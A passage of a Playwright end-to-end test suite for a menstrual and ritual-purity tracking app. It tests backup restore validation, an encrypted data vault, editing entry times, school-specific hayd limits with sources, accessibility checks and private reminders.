        const chooserPromise = page.waitForEvent('filechooser');
        await page.locator('#settingsRestoreBtn').click();
        const chooser = await chooserPromise;

        await chooser.setFiles({
            name: 'broken-backup-es.json',
            mimeType: 'application/json',
            buffer: Buffer.from('{broken_json]', 'utf8')
        });

        await expect(page.locator('#restorePreviewContainer')).toHaveCount(0);
        await expect(page.locator('#toast-container')).toContainText('Archivo inválido', {timeout: 10000});
    });

    test('30. Restore Audit: rejected oversized import is recorded', async ({page}) => {
        await page.addInitScript(() => localStorage.setItem('tahara_onboarded', 'true'));
        await page.goto('/');
        await page.locator('button[data-tab="settings"]').click();

        const chooserPromise = page.waitForEvent('filechooser');
        await page.locator('#settingsRestoreBtn').click();
        const chooser = await chooserPromise;

        const tooLargePayload = `{\"x\":\"${'a'.repeat(2 * 1024 * 1024)}\"}`;
        await chooser.setFiles({
            name: 'oversized-audit-check.json',
            mimeType: 'application/json',
            buffer: Buffer.from(tooLargePayload, 'utf8')
        });

        const audit = await page.evaluate(() => JSON.parse(localStorage.getItem('tahara_restore_audit') || '[]'));
        expect(Array.isArray(audit)).toBe(true);
        expect(audit.some(e => e.event === 'restore_rejected_too_large')).toBe(true);
    });

    test('31. Restore Audit: successful restore is recorded', async ({page}) => {
        await page.addInitScript(() => localStorage.setItem('tahara_onboarded', 'true'));
        await page.goto('/');
        await page.locator('button[data-tab="settings"]').click();

        const payload = {
            schema_version: 1,
            tahara_status: 'hayd',
            tahara_last_changed: new Date().toISOString(),
            tahara_history: [{status: 'hayd', time: new Date().toISOString()}],
            tahara_fasting: {missed: 2, paid: 0},
            tahara_logs: {},
            export_date: new Date().toISOString()
        };

        await page.evaluate((data) => window.showRestorePreview(data), payload);
        await Promise.all([
            page.waitForNavigation({waitUntil: 'load'}),
            page.locator('#restorePreviewContainer .modal-confirm-btn').click(),
        ]);

        const audit = await page.evaluate(() => JSON.parse(localStorage.getItem('tahara_restore_audit') || '[]'));
        expect(Array.isArray(audit)).toBe(true);
        expect(audit.some(e => e.event === 'restore_applied')).toBe(true);
    });

    test('32. Resilience: strings.json failure falls back to built-in labels', async ({page}) => {
        await page.route('**/strings.json', route => route.abort());
        await page.addInitScript(() => localStorage.setItem('tahara_onboarded', 'true'));
        await page.goto('/');

        await expect(page.locator('#current-state-text')).toHaveText('Purity');
        await expect(page.locator('#mainActionBtn')).toContainText('Flow started now');

        await page.locator('button[data-tab="calendar"]').click();
        await expect(page.locator('#moodOptions button').first()).not.toHaveText('');
    });

    test('33. UI Sync: rapid status toggles remain consistent in UI and storage', async ({page}) => {
        await page.addInitScript(() => localStorage.setItem('tahara_onboarded', 'true'));
        await page.goto('/');
        await page.waitForFunction(() => window.App && window.App.status === 'purity');

        const mainBtn = page.locator('#mainActionBtn');
        await expect(mainBtn).toBeVisible();

        await page.evaluate(() => {
            const btn = document.getElementById('mainActionBtn');
            for (let i = 0; i < 7; i++) btn.click();
        });

        await page.waitForFunction(() => window.App && window.App.pendingStatusOps === 0, null, {timeout: 10000});
        await expect(mainBtn).toBeVisible({timeout: 10000});

        const runtimeState = await page.evaluate(() => ({
            status: window.App.status,
            historyLen: window.App.history.length,
            firstStatus: window.App.history[0]?.status
        }));
        expect(runtimeState.historyLen).toBeGreaterThan(0);
        expect(runtimeState.firstStatus).toBe(runtimeState.status);
        const parityExpectedStatus = runtimeState.historyLen % 2 === 1 ? 'hayd' : 'purity';
        expect(runtimeState.status).toBe(parityExpectedStatus);

        const dbStatus = await getIndexedDBData(page, 'status');
        const dbHistory = await getIndexedDBData(page, 'history');
        expect(dbStatus.status).toBe(runtimeState.status);
        expect(dbHistory.length).toBe(runtimeState.historyLen);
        expect(dbHistory[0].status).toBe(runtimeState.firstStatus);

        const uiStatus = await page.locator('#current-state-text').innerText();
        expect(uiStatus).toContain(runtimeState.status === 'hayd' ? 'Hayd' : 'Purity');
    });

    // ------------------------------------------------------------------
    // Data safety. Rule: safe if the app is killed halfway, and never
    // delete or replace what could not be read.
    // ------------------------------------------------------------------

    /** A clean Android app with onboarding done and the fingerprint prompt answered "yes". */
    async function freshAppWithVaultSupport(page) {
        await fakeAndroid(page);
        await page.addInitScript(() => localStorage.setItem('tahara_onboarded', 'true'));
        await page.goto('/');
        await page.evaluate(async () => {
            localStorage.clear();
            const dbs = await window.indexedDB.databases();
            await Promise.all(dbs.map((db) => new Promise((resolve) => {
                const request = window.indexedDB.deleteDatabase(db.name);
                request.onsuccess = request.onerror = request.onblocked = () => resolve();
            })));
        });
        await page.reload();
        await page.waitForFunction(() => window.App && window.App.status === 'purity');
    }

    async function turnVaultOn(page) {
        await page.locator('button[data-tab="settings"]').click();
        await page.locator('#vaultToggle + div').click();
        await page.waitForFunction(() => localStorage.getItem('tahara_vault_enabled') === 'true');
        await expect(page.locator('#toast-container')).toContainText('Vault enabled');
    }

    async function logFlowStarted(page) {
        await page.locator('button[data-tab="home"]').click();
        await page.locator('#mainActionBtn').click();
        await expect(page.locator('#current-state-text')).toContainText('Hayd');
        await page.waitForFunction(() => window.App.pendingStatusOps === 0);
    }

    async function unlock(page) {
        await expect(page.locator('#vaultLockScreen')).toBeVisible();
        await page.locator('#vaultUnlockBtn').click();
        await expect(page.locator('#vaultLockScreen')).toBeHidden();
    }

    /** From now on every write to the database fails, as on a full or broken disk. */
    async function breakDatabaseWrites(page) {
        await page.evaluate(() => {
            IDBObjectStore.prototype.put = function () {
                throw new DOMException('disk full', 'QuotaExceededError');
            };
        });
    }

    test('34. Reset with the vault on: what is logged afterwards survives a restart', async ({page}) => {
        await freshAppWithVaultSupport(page);
        await turnVaultOn(page);

        await page.locator('#settingsResetBtn').click();
        await page.locator('#customConfirmModal .modal-confirm-btn').click();
        await expect(page.locator('#toast-container')).toContainText('All data reset');

        await logFlowStarted(page);

        await page.reload();
        await unlock(page);
        await expect(page.locator('#current-state-text')).toContainText('Hayd');
        expect(await page.evaluate(() => window.App.history.length)).toBe(1);
    });

    test('35. Encrypted data with the vault switch lost: the app asks for the key and keeps the data', async ({page}) => {
        await freshAppWithVaultSupport(page);
        await turnVaultOn(page);
        await logFlowStarted(page);

        // The state version 2.3 left behind after "Reset All Data" with the vault on.
        await page.evaluate(() => localStorage.removeItem('tahara_vault_enabled'));
        await page.reload();

        await expect(page.locator('#vaultLockScreen')).toBeVisible();
        expect(await getIndexedDBData(page, 'history')).toBeInstanceOf(Object);
        expect(await page.evaluate(() => localStorage.getItem('tahara_vault_enabled'))).toBe('true');

        await unlock(page);
        await expect(page.locator('#current-state-text')).toContainText('Hayd');
        expect(await page.evaluate(() => window.App.history.length)).toBe(1);
    });

    test('36. Turning the vault off: if the data cannot be rewritten, the key is kept', async ({page}) => {
        await freshAppWithVaultSupport(page);
        await turnVaultOn(page);
        await logFlowStarted(page);

        await breakDatabaseWrites(page);
        await page.locator('button[data-tab="settings"]').click();
        await page.locator('#vaultToggle + div').click();
        await expect(page.locator('#toast-container')).toContainText('Auth failed');

        const after = await page.evaluate(() => ({
            enabled: localStorage.getItem('tahara_vault_enabled'),
            hasKey: sessionStorage.getItem('__fake_keystore') !== null,
            toggle: document.getElementById('vaultToggle').checked
        }));
        expect(after).toEqual({enabled: 'true', hasKey: true, toggle: true});

        await page.reload();
        await unlock(page);
        await expect(page.locator('#current-state-text')).toContainText('Hayd');
    });

    test('37. Turning the vault off rewrites the data as plain data, then forgets the key', async ({page}) => {
        await freshAppWithVaultSupport(page);
        await turnVaultOn(page);
        await logFlowStarted(page);

        await page.locator('button[data-tab="settings"]').click();
        await page.locator('#vaultToggle + div').click();
        await expect(page.locator('#toast-container')).toContainText('Vault disabled');

        const history = await getIndexedDBData(page, 'history');
        expect(Array.isArray(history)).toBe(true);
        expect(history[0].status).toBe('hayd');
        expect(await page.evaluate(() => sessionStorage.getItem('__fake_keystore'))).toBeNull();

        await page.reload();
        await expect(page.locator('#vaultLockScreen')).toBeHidden();
        await expect(page.locator('#current-state-text')).toContainText('Hayd');
    });

    test('38. A save that fails is said out loud and the screen goes back', async ({page}) => {
        await freshAppWithVaultSupport(page);
        await breakDatabaseWrites(page);

        await page.locator('#mainActionBtn').click();

        await expect(page.locator('#toast-container')).toContainText('Could not save');
        await expect(page.locator('#current-state-text')).toContainText('Purity');
        expect(await page.evaluate(() => window.App.history.length)).toBe(0);
    });

    test('39. Data the key cannot open is reported and never replaced', async ({page}) => {
        await freshAppWithVaultSupport(page);
        await turnVaultOn(page);
        await logFlowStarted(page);
        const before = Array.from(await page.evaluate(async () => {
            const db = await new Promise((r) => {
                const open = indexedDB.open('tahara_db');
                open.onsuccess = () => r(open.result);
            });
            return new Promise((r) => {
                const request = db.transaction('history').objectStore('history').get('data');
                request.onsuccess = () => r(Array.from(request.result));
            });
        }));

        // Another key in place of the right one: the data cannot be opened.
        await page.evaluate(() => {
            const other = new Uint8Array(32).fill(7);
            sessionStorage.setItem('__fake_keystore', btoa(String.fromCharCode(...other)));
        });
        await page.reload();
        await unlock(page);

        await expect(page.locator('#dataProblemBanner')).toBeVisible();
        await expect(page.locator('#dataProblemBanner')).toContainText('could not be read');

        await page.locator('#mainActionBtn').click();
        await expect(page.locator('#toast-container')).toContainText('Could not save');

        const after = await page.evaluate(async () => {
            const db = await new Promise((r) => {
                const open = indexedDB.open('tahara_db');
                open.onsuccess = () => r(open.result);
            });
            return new Promise((r) => {
                const request = db.transaction('history').objectStore('history').get('data');
                request.onsuccess = () => r(Array.from(request.result));
            });
        });
        expect(after).toEqual(before);
    });

    test('40. Restore keeps a copy of what it replaces', async ({page}) => {
        await freshAppWithVaultSupport(page);
        await logFlowStarted(page);

        await page.evaluate(() => window.showRestorePreview({
            schema_version: 1,
            tahara_status: 'purity',
            tahara_last_changed: '2025-12-06T08:00:00.000Z',
            tahara_history: [
                {status: 'purity', time: '2025-12-06T08:00:00.000Z'},
                {status: 'hayd', time: '2025-12-01T08:00:00.000Z'}
            ],
            tahara_fasting: {missed: 3, paid: 1},
            tahara_logs: {},
            export_date: '2025-12-07T08:00:00.000Z'
        }));
        await Promise.all([
            page.waitForEvent('load'),
            page.locator('#restorePreviewContainer .modal-confirm-btn').click()
        ]);
        await page.waitForFunction(() => window.App && window.App.history.length === 2);

        const copy = await getIndexedDBData(page, 'history', 'before_restore');
        expect(copy.length).toBe(1);
        expect(copy[0].status).toBe('hayd');
        expect((await getIndexedDBData(page, 'fasting')).missed).toBe(3);
    });

    // ------------------------------------------------------------------
    // 3.0: log a change that happened earlier, change an entry's time,
    // choose the school, accessible screens, true vault, private reminders.
    // ------------------------------------------------------------------

    const pad = (n) => String(n).padStart(2, '0');
    const pickerDate = (d) => `${d.getFullYear()}-${pad(d.getMonth() + 1)}-${pad(d.getDate())}`;

    /**
     * Writes saved data straight into the app's database, in the format of src/lib/db.js
     * (each store keeps its value under the key "data"). With encrypt, the values are
     * encrypted (12-byte IV + AES-GCM) with a new key, stored the way the 2.3 website vault
     * stored it. The tests do not load the app's own modules: they are bundled.
     */
    async function saveStores(page, values, {encrypt = false} = {}) {
        await page.evaluate(async ({values, encrypt}) => {
            let key = null;
            if (encrypt) {
                key = await crypto.subtle.generateKey({name: 'AES-GCM', length: 256}, true, ['encrypt', 'decrypt']);
                const raw = new Uint8Array(await crypto.subtle.exportKey('raw', key));
                localStorage.setItem('tahara_master_key', btoa(String.fromCharCode(...raw)));
            }
            const db = await new Promise((resolve, reject) => {
                const request = indexedDB.open('tahara_db', 1);
                request.onsuccess = () => resolve(request.result);
                request.onerror = () => reject(request.error);
            });
            for (const [store, value] of Object.entries(values)) {
                let stored = value;
                if (key) {
                    const iv = crypto.getRandomValues(new Uint8Array(12));
                    const plain = new TextEncoder().encode(JSON.stringify(value));
                    const sealed = new Uint8Array(await crypto.subtle.encrypt({name: 'AES-GCM', iv}, key, plain));
                    stored = new Uint8Array(iv.length + sealed.length);
                    stored.set(iv);
                    stored.set(sealed, iv.length);
                }
                await new Promise((resolve, reject) => {
                    const tx = db.transaction(store, 'readwrite');
                    tx.objectStore(store).put(stored, 'data');
                    tx.oncomplete = resolve;
                    tx.onerror = () => reject(tx.error);
                });
            }
            db.close();
        }, {values, encrypt});
    }

    /** A set-up app with the given history (newest first) already saved. */
    async function appWithHistory(page, history) {
        await page.addInitScript(() => localStorage.setItem('tahara_onboarded', 'true'));
        await page.goto('/');
        await page.waitForFunction(() => window.App && window.calculateStats);
        await saveStores(page, {
            history,
            status: {status: history[0]?.status || 'purity', lastChanged: history[0]?.time || new Date().toISOString()},
            fasting: {missed: 0, paid: 0},
            logs: {}
        });
        await page.reload();
        await page.waitForFunction((n) => window.App && window.App.history.length === n, history.length);
    }

    test('41. A flow that started earlier is logged at the chosen time', async ({page}) => {
        const DAY = 86400000;
        const older = new Date(Date.now() - 20 * DAY);
        await appWithHistory(page, [{status: 'purity', time: older.toISOString()}]);

        await page.locator('#earlierBtn').click();
        await expect(page.locator('#timeSheet')).toBeVisible();
        await expect(page.locator('#timeSheetTitle')).toHaveText('When did the flow start?');

        // In the future: refused.
        const tomorrow = new Date(Date.now() + DAY);
        await page.locator('#timeSheetDate').fill(pickerDate(tomorrow));
        await expect(page.locator('#timeSheetSummary')).toHaveText('This time is in the future.');
        await expect(page.locator('#timeSheetSave')).toBeDisabled();

        // Before the entry before: refused.
        await page.locator('#timeSheetDate').fill(pickerDate(new Date(older.getTime() - DAY)));
        await expect(page.locator('#timeSheetSummary')).toContainText('the entry before');
        await expect(page.locator('#timeSheetSave')).toBeDisabled();

        // Yesterday at 22:30: said back in plain words, then saved.
        const yesterday = new Date(Date.now() - DAY);
        await page.locator('#timeSheetDate').fill(pickerDate(yesterday));
        await page.locator('#timeSheetTime').fill('22:30');
        await expect(page.locator('#timeSheetSummary')).toContainText('Flow started yesterday at');
        await expect(page.locator('#timeSheetSummary')).toContainText('ago');
        await page.locator('#timeSheetSave').click();

        await expect(page.locator('#timeSheet')).toBeHidden();
        await expect(page.locator('#current-state-text')).toHaveText('Hayd');
        await page.waitForFunction(() => window.App.pendingStatusOps === 0);
        const expected = new Date(yesterday.getFullYear(), yesterday.getMonth(), yesterday.getDate(), 22, 30).getTime();
        const saved = await getIndexedDBData(page, 'history');
        expect(saved.length).toBe(2);
        expect(saved[0].status).toBe('hayd');
        expect(new Date(saved[0].time).getTime()).toBe(expected);
        expect(new Date((await getIndexedDBData(page, 'status')).lastChanged).getTime()).toBe(expected);
    });

    test('42. The time of any entry can be changed, only between its neighbours', async ({page}) => {
        const base = new Date();
        base.setHours(12, 0, 0, 0);
        const at = (days) => new Date(base.getTime() - days * 86400000);
        await appWithHistory(page, [
            {status: 'hayd', time: at(2).toISOString()},
            {status: 'purity', time: at(12).toISOString()},
            {status: 'hayd', time: at(18).toISOString()}
        ]);

        await page.locator('button[data-tab="history"]').click();
        const edit = page.locator('[data-edit-index="1"]');
        await expect(edit).toHaveAttribute('aria-label', /^Change the time of Purity, /);
        await expect(page.locator('[data-delete-index="1"]')).toHaveAttribute('aria-label', /^Delete Purity, /);
        await edit.click();
        await expect(page.locator('#timeSheetTitle')).toHaveText('Change the time');

        // After the newer entry: refused.
        await page.locator('#timeSheetDate').fill(pickerDate(at(1)));
        await expect(page.locator('#timeSheetSummary')).toContainText('the entry after');
        await expect(page.locator('#timeSheetSave')).toBeDisabled();

        // Between its neighbours: saved, order unchanged.
        await page.locator('#timeSheetDate').fill(pickerDate(at(10)));
        await page.locator('#timeSheetTime').fill('08:15');
        await page.locator('#timeSheetSave').click();
        await expect(page.locator('#toast-container')).toContainText('Time changed');

        const saved = await getIndexedDBData(page, 'history');
        expect(saved.map((e) => e.status)).toEqual(['hayd', 'purity', 'hayd']);
        const want = at(10);
        want.setHours(8, 15, 0, 0);
        expect(new Date(saved[1].time).getTime()).toBe(want.getTime());
    });

    test('43. "Change" on the home screen changes the newest entry and the live count', async ({page}) => {
        const DAY = 86400000;
        await appWithHistory(page, [
            {status: 'hayd', time: new Date(Date.now() - 3600000).toISOString()},
            {status: 'purity', time: new Date(Date.now() - 20 * DAY).toISOString()}
        ]);
        await expect(page.locator('#undoBtn')).toHaveCount(0);
        await page.locator('#changeLastBtn').click();
        await expect(page.locator('#timeSheetTitle')).toHaveText('Change the time');

        const twoDaysAgo = new Date(Date.now() - 2 * DAY);
        await page.locator('#timeSheetDate').fill(pickerDate(twoDaysAgo));
        await page.locator('#timeSheetSave').click();
        await expect(page.locator('#time-elapsed')).toContainText(/^2d /);
        const status = await getIndexedDBData(page, 'status');
        expect(status.status).toBe('hayd');
        expect(Math.round((Date.now() - new Date(status.lastChanged).getTime()) / DAY)).toBe(2);
    });

    test('44. "I am not sure" tracks the days with no school limit', async ({page}) => {
        await page.goto('/');
        await page.evaluate(() => localStorage.clear());
        await page.reload();
        await page.locator('#onbNextBtn').click();
        await page.locator('[data-madhhab="none"]').click();
        await page.locator('#onbNextBtn').click();
        await page.locator('#onbNextBtn').click();
        await expect(page.locator('#onboardingModal')).toBeHidden();
        expect(await page.evaluate(() => localStorage.getItem('tahara_madhhab'))).toBe('none');

        // 20 days of flow: no school's limit is shown as a warning.
        await page.evaluate(() => {
            window.App.status = 'hayd';
            window.App.lastChanged = new Date(Date.now() - 20 * 86400000).toISOString();
            window.App.history = [{status: 'hayd', time: window.App.lastChanged}];
        });
        await expect(page.locator('#factMain')).toHaveText('Day 21 of this flow.');
        await expect(page.locator('#factLimit')).toBeHidden();
        await expect(page.locator('#factNote')).toBeHidden();

        await page.locator('button[data-tab="settings"]').click();
        await expect(page.locator('#madhhabSelect')).toHaveValue('none');
        await expect(page.locator('#madhhabLimits')).toHaveText('No school chosen. The app only counts your days.');
        await page.locator('#madhhabSelect').selectOption('hanbali');
        await expect(page.locator('#madhhabLimits')).toContainText('Longest hayd: 15 days.');
        await expect(page.locator('#madhhabLimits')).toContainText('Shortest purity between two hayd: 13 days.');
        await expect(page.locator('#madhhabLimits')).toContainText('Source: Zad al-Mustaqni.');
    });

    test('45. Users from before 3.0 who never chose a school keep Hanafi', async ({page}) => {
        await page.addInitScript(() => localStorage.setItem('tahara_onboarded', 'true'));
        await page.goto('/');
        await expect(page.locator('#onboardingModal')).toBeHidden();
        expect(await page.evaluate(() => window.App.madhhab)).toBe('hanafi');
    });

    test('46. Pinch zoom is allowed and the smallest text is at least 11 px', async ({page}) => {
        await page.addInitScript(() => localStorage.setItem('tahara_onboarded', 'true'));
        await page.goto('/');
        const viewport = await page.locator('meta[name="viewport"]').getAttribute('content');
        expect(viewport).not.toContain('user-scalable=no');
        expect(viewport).not.toContain('maximum-scale');

        for (const tab of ['home', 'calendar', 'history', 'fasting', 'settings']) {
            await page.locator(`button[data-tab="${tab}"]`).click();
            const smallest = await page.evaluate(() => {
                let min = Infinity;
                for (const node of document.querySelectorAll('body *')) {
                    if (!node.offsetParent || !node.childNodes.length) continue;
                    const hasText = [...node.childNodes].some((c) => c.nodeType === 3 && c.textContent.trim());
                    if (hasText) min = Math.min(min, parseFloat(getComputedStyle(node).fontSize));
                }
                return min;
            });
            expect(smallest, `smallest text on ${tab}`).toBeGreaterThanOrEqual(11);
        }
    });

    test('47. A website vault from before 3.0 can still be unlocked and turned off', async ({page}) => {
        await page.addInitScript(() => {
            localStorage.setItem('tahara_onboarded', 'true');
            if (navigator.credentials) navigator.credentials.get = async () => ({});
        });
        await page.goto('/');
        await page.waitForFunction(() => window.App && window.calculateStats);
        // The state 2.3 left on the website: key in the browser, data encrypted.
        await page.evaluate(() => {
            localStorage.setItem('tahara_webauthn_id', btoa('\x01\x02\x03\x04'));
            localStorage.setItem('tahara_vault_enabled', 'true');
        });
        const time = new Date(Date.now() - 3600000).toISOString();
        await saveStores(page, {
            history: [{status: 'hayd', time}],
            status: {status: 'hayd', lastChanged: time},
            fasting: {missed: 0, paid: 0},
            logs: {}
        }, {encrypt: true});
        expect(await getIndexedDBData(page, 'history')).toBeInstanceOf(Object);

        await page.reload();
        await expect(page.locator('#vaultLockScreen')).toBeVisible();
        await page.locator('#vaultUnlockBtn').click();
        await expect(page.locator('#vaultLockScreen')).toBeHidden();
        await expect(page.locator('#current-state-text')).toHaveText('Hayd');

        await page.locator('button[data-tab="settings"]').click();
        await expect(page.locator('#vaultToggleRow')).toBeVisible();
        await expect(page.locator('#vaultWebOn')).toBeVisible();
        await page.locator('#vaultToggle + div').click();
        await expect(page.locator('#toast-container')).toContainText('Vault disabled');

        const history = await getIndexedDBData(page, 'history');
        expect(Array.isArray(history)).toBe(true);
        expect(history[0].status).toBe('hayd');
        await expect(page.locator('#vaultWebOnly')).toBeVisible();
        await expect(page.locator('#vaultToggleRow')).toBeHidden();
    });

    test('48. Erase from the lock screen needs two confirmations', async ({page}) => {
        await freshAppWithVaultSupport(page);
        await turnVaultOn(page);
        await logFlowStarted(page);
        await page.reload();
        await expect(page.locator('#vaultLockScreen')).toBeVisible();

        await page.locator('#vaultPanicBtn').click();
        await page.locator('#customConfirmModal .modal-confirm-btn').click();
        await expect(page.locator('#customConfirmModal')).toContainText('Erase everything?');
        await page.locator('#customConfirmModal .modal-cancel-btn').click();
        await expect(page.locator('#customConfirmModal')).toHaveCount(0);
        expect(await getIndexedDBData(page, 'history')).toBeInstanceOf(Object);

        await page.locator('#vaultPanicBtn').click();
        await page.locator('#customConfirmModal .modal-confirm-btn').click();
        await page.locator('#customConfirmModal .modal-confirm-btn').click();

        // Everything is gone: no vault, no key, no entries, and the app opens unlocked.
        await page.waitForFunction(() => window.App && window.App.status && localStorage.getItem('tahara_vault_enabled') === null);
        await expect(page.locator('#vaultLockScreen')).toBeHidden();
        expect(await page.evaluate(() => sessionStorage.getItem('__fake_keystore'))).toBeNull();
        expect(await page.evaluate(() => window.App.history.length)).toBe(0);
    });

    test('49. Reminders: off for new users, asked only by the switch, private on the lock screen', async ({page}) => {
        await fakeAndroid(page);
        await page.goto('/');
        await page.evaluate(() => {
            localStorage.clear();
            localStorage.setItem('__notif_permission', 'prompt'); // not asked yet
        });
        await page.reload();
        // A new user finishes the first start.
        await page.locator('#onbNextBtn').click();
        await page.locator('[data-madhhab="hanafi"]').click();
        await page.locator('#onbNextBtn').click();
        await page.locator('#onbNextBtn').click();
        await page.waitForFunction(() => window.App.fastingReminderEnabled !== undefined);
        expect(await page.evaluate(() => window.App.fastingReminderEnabled)).toBe(false);

        // A missed fast: no permission question, nothing on the lock screen.
        await page.locator('button[data-tab="fasting"]').click();
        await page.locator('#btnMissedAdd').click();
        await page.locator('#btnMissedAdd').click();
        await expect(page.locator('#totalMissed')).toHaveText('2');
        let calls = await page.evaluate(() => window.__notifs);
        expect(calls.requested).toBe(0);
        expect(calls.scheduled).toEqual([]);

        // The switch asks once, then sets a reminder with no number and no subject.
        await page.locator('button[data-tab="settings"]').click();
        await page.locator('#fastingReminderToggle + div').click();
        await page.waitForFunction(() => window.__notifs.scheduled.some((n) => n.id === 2));
        calls = await page.evaluate(() => window.__notifs);
        expect(calls.requested).toBe(1);
        const weekly = calls.scheduled.find((n) => n.id === 2);
        expect(`${weekly.title} ${weekly.body}`).not.toMatch(/\d/);
        expect(`${weekly.title} ${weekly.body}`).not.toMatch(/fast|ramadan/i);

        // Turning the daily one on and off leaves the weekly one alone.
        const weeklyCancelsBefore = calls.cancelled.filter((id) => id === 2).length;
        await page.locator('#reminderToggle + div').click();
        await page.waitForFunction(() => window.__notifs.scheduled.some((n) => n.id === 1));
        await page.locator('#reminderToggle + div').click();
        await page.waitForTimeout(300);
        calls = await page.evaluate(() => window.__notifs);
        const lastCancel = calls.cancelled[calls.cancelled.length - 1];
        expect(lastCancel).toBe(1);
        expect(calls.cancelled.filter((id) => id === 2).length).toBe(weeklyCancelsBefore);
    });

    test('50. Users from before 3.0 keep the weekly reminder, with the new private text', async ({page}) => {
        await fakeAndroid(page);
        await page.addInitScript(() => localStorage.setItem('tahara_onboarded', 'true'));
        await page.goto('/');
        await page.waitForFunction(() => window.App && window.calculateStats);
        await saveStores(page, {fasting: {missed: 3, paid: 1}});
        await page.evaluate(() => localStorage.removeItem('tahara_fasting_reminder'));
        await page.reload();
        await page.waitForFunction(() => window.__notifs.scheduled.some((n) => n.id === 2));
        const calls = await page.evaluate(() => window.__notifs);
        expect(await page.evaluate(() => localStorage.getItem('tahara_fasting_reminder'))).toBe('true');
        expect(calls.requested).toBe(0);
        const weekly = calls.scheduled.find((n) => n.id === 2);
        expect(weekly.body).not.toMatch(/\d/);
    });

    test('51. Without notification permission, nothing asks and nothing is set', async ({page}) => {
        await fakeAndroid(page);
        await page.addInitScript(() => {
            localStorage.setItem('tahara_onboarded', 'true');
            localStorage.setItem('__notif_permission', 'denied');
        });
        await page.goto('/');
        await page.locator('button[data-tab="fasting"]').click();
        await page.locator('#btnMissedAdd').click();
        await expect(page.locator('#totalMissed')).toHaveText('1');
        await page.waitForTimeout(500);
        const calls = await page.evaluate(() => window.__notifs);
        expect(calls.requested).toBe(0);
        expect(calls.scheduled).toEqual([]);
    });

    // ------------------------------------------------------------------
    // 3.0: the home screen shows facts with their source, never an instruction.
    // ------------------------------------------------------------------

    const DAY = 86400000;
    const ago = (days) => new Date(Date.now() - days * DAY).toISOString();

    test('52. Past the limit of the school: the fact, its source and "ask a scholar"', async ({page}) => {
        await page.addInitScript(() => localStorage.setItem('tahara_madhhab', 'hanafi'));
        await appWithHistory(page, [{status: 'hayd', time: ago(11.1)}]);

        await expect(page.locator('#factMain')).toHaveText('Day 12 of this flow.');
        await expect(page.locator('#factLimit')).toHaveText('Hanafi: the longest hayd is 10 days. Source: Mukhtasar al-Quduri.');
        await expect(page.locator('#factNote')).toHaveText('You are past that limit. Ask a scholar about your prayers.');
    });

    test('53. Inside the limit there is no note, and Maliki uses the habit', async ({page}) => {
        await page.addInitScript(() => {
            localStorage.setItem('tahara_madhhab', 'maliki');
            localStorage.setItem('tahara_habitDays', '5');
        });
        await appWithHistory(page, [{status: 'hayd', time: ago(4.5)}]);

        await expect(page.locator('#factMain')).toHaveText('Day 5 of this flow.');
        await expect(page.locator('#factLimit')).toHaveText('Maliki: the longest hayd is your habit plus 3 days, at most 15 days. For you: 8 days. Source: Mukhtasar Khalil.');
        await expect(page.locator('#factNote')).toBeHidden();
    });

    test('54. Unusual cases are named and sent to a scholar, not ruled on', async ({page}) => {
        await page.addInitScript(() => localStorage.setItem('tahara_madhhab', 'hanafi'));
        // A flow of 2 days, then purity: shorter than the Hanafi shortest hayd.
        await appWithHistory(page, [{status: 'purity', time: ago(1)}, {status: 'hayd', time: ago(3)}]);
        await expect(page.locator('#factMain')).toHaveText('Day 2 of purity.');
        await expect(page.locator('#factLimit')).toHaveText('Hanafi: the shortest purity between two hayd is 15 days. Source: Mukhtasar al-Quduri.');
        await expect(page.locator('#factNote')).toHaveText('Your last flow lasted 2 days. That is less than the shortest hayd in this school (3 days). Ask a scholar about its status.');

        // A new flow 10 days after the last one ended.
        await appWithHistory(page, [{status: 'hayd', time: ago(1)}, {status: 'purity', time: ago(11)}, {status: 'hayd', time: ago(16)}]);
        await expect(page.locator('#factNote')).toHaveText('This flow started 10 days after the last one ended. That is less than the shortest purity in this school. Ask a scholar about its status.');

        // A flow of 12 days, then purity.
        await appWithHistory(page, [{status: 'purity', time: ago(1)}, {status: 'hayd', time: ago(13)}]);
        await expect(page.locator('#factNote')).toHaveText('Your last flow lasted 12 days. That is more than the longest hayd in this school (10 days). Ask a scholar about the prayers of those days.');
    });

    test('55. The home screen never tells her what to pray, at any hour, in any language', async ({page}) => {
        const strings = JSON.parse(require('node:fs').readFileSync(require('node:path').join(__dirname, '../www/strings.json'), 'utf8'));
        const directive = /\b(fajr|zuhr|dhuhr|asr|maghrib|isha|ghusl)\b|الفجر|الظهر|العصر|المغرب|العشاء|اغتسلي|worship|عبادة|adoration|adoración|adorazione/i;
        for (const lang of ['en', 'ar', 'fr', 'es', 'it']) {
            for (const [key, value] of Object.entries(strings[lang])) {
                if (key === 'app_keywords') continue; // search words for the website, not a message
                expect(value, `${lang}.${key}`).not.toMatch(directive);
            }
        }
        // Every language has every fact and note: no language says more or less than another.
        const factKeys = Object.keys(strings.en).filter((k) => /^(fact_|note_|limit_)/.test(k));
        expect(factKeys.length).toBeGreaterThanOrEqual(15);
        for (const lang of ['ar', 'fr', 'es', 'it']) {
            for (const key of factKeys) {
                expect(strings[lang][key], `${lang}.${key}`).toBeTruthy();
                const marks = (text) => (text.match(/%\w+%/g) || []).sort();
                expect(marks(strings[lang][key]), `${lang}.${key}`).toEqual(marks(strings.en[key]));
            }
        }

        // Just became pure: the same card in the morning, afternoon and evening.
        await page.addInitScript(() => localStorage.setItem('tahara_madhhab', 'shafi'));
        await appWithHistory(page, [{status: 'purity', time: ago(0.01)}, {status: 'hayd', time: ago(6)}]);
        await expect(page.locator('#factMain')).toHaveText('Day 1 of purity.');
        await expect(page.locator('#factNote')).toBeHidden();
        await expect(page.locator('#view-home')).not.toContainText(/pray|ghusl/i);
    });

    test('56. Settings show the limits the app uses for the chosen school', async ({page}) => {
        await page.addInitScript(() => {
            localStorage.setItem('tahara_onboarded', 'true');
            localStorage.setItem('tahara_madhhab', 'maliki');
        });
        await page.goto('/');
        await page.locator('button[data-tab="settings"]').click();
        const limits = page.locator('#madhhabLimits');
        await expect(limits).toContainText('Shortest hayd: no minimum.');
        await expect(limits).toContainText('Longest hayd: your habit plus 3 days, at most 15 days.');
        await expect(limits).toContainText('Shortest purity between two hayd: 15 days.');
        await expect(limits).toContainText('Source: Mukhtasar Khalil.');

        await page.locator('#madhhabSelect').selectOption('hanafi');
        await expect(limits).toContainText('Shortest hayd: 3 days.');
        await expect(limits).toContainText('Longest hayd: 10 days.');
    });

    test('57. Android: the status bar and navigation bar icons follow the theme', async ({page}) => {
        await fakeAndroid(page);
        await page.addInitScript(() => localStorage.setItem('tahara_onboarded', 'true'));
